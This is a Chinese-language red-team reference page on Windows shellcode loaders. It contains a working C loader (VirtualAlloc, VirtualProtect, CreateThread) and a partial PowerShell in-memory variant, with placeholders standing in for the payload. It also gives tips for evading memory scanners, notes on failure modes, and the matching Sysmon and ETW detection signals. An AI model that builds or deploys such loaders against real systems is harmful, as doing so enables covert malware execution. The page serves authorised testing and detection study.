# Windows 加载器基础（R-SHC-05）

- 适用系统与版本：Windows x64（Win32 API）；命令形态以 Windows 为目标，本批未在 Windows 实机执行（Linux WSL 靶场无法验证 Win32 API）。
- 前提：目标进程与调用方同位数、具备可执行内存分配权限。
- 占位符：`<SHELLCODE_FILE>`。
- 证据状态：文档核对（依据 Microsoft Win32 文档；本库已归档相关原文，本批未实机运行）。

## 典型调用顺序

```c
// 1) VirtualAlloc 申请可读写内存（或 RWX）；2) RtlMoveMemory/memcpy 写入 shellcode
// 3) VirtualProtect 改保护；4) CreateThread 执行；5) WaitForSingleObject 等结束
LPVOID mem = VirtualAlloc(NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
RtlMoveMemory(mem, buf, len);
DWORD oldProt;
VirtualProtect(mem, len, PAGE_EXECUTE_READ, &oldProt);
HANDLE h = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
WaitForSingleObject(h, INFINITE);
```

判读（文档核对）：
- `VirtualAlloc` 分配必须 `MEM_COMMIT`；只 `MEM_RESERVE` 不能写。
- 先把页设成 `PAGE_READWRITE` 写入、再 `PAGE_EXECUTE_READ` 执行，比直接申请 RWX 更少被内存扫描命中（RWX 私有大页是常见告警特征）。
- `CreateThread` 入口是 `LPTHREAD_START_ROUTINE`；shellcode 结束时最好用 `exit` 或 `ExitThread`，否则从入口 `ret` 会落到未定义地址。

## PowerShell 内联变体（文档核对）

```powershell
# 通过反射把字节数组加载到内存执行（常见无文件形态；仅用于授权测试）
$buf = [Convert]::FromBase64String('<BASE64_SHELLCODE>')
$mem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($buf.Length)
[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $mem, $buf.Length)
# 之后需要修改保护并调用 Calli，或直接用 Add-Type 声明的 P/Invoke
```

判读：`AllocHGlobal` 得到的内存默认 RW，直接跳转会被 DEP 拦下；要配合 `VirtualProtect` 或 `VirtualAlloc` 完成改保护，相关机制见 [检测响应/内存与执行环境/进程注入家族](../../../检测响应/内存与执行环境/进程注入家族/README.md)。

## 失败输出与下一分支

- 跳转到内存后进程崩溃：页仍是 NX（没调 `VirtualProtect`）或架构/位数不匹配。
- `VirtualAlloc` 返回 NULL：配额不足或参数缺 `MEM_COMMIT`。
- 杀软拦截：`CreateThread` 指向非模块内存属于强特征，见 [检测观测.md](检测观测.md)。

## 对应检测观测

- Sysmon EventID 8（CreateRemoteThread）/ 10（ProcessAccess）；ETW 的 `VirtualAlloc`/`VirtualProtect` 调用链；内存扫描针对 RWX 与私有可执行页。

## 来源与许可

- API 名称与参数含义依据 Microsoft Win32 文档（文档 CC BY 4.0）；本批为文档核对，未实机执行。
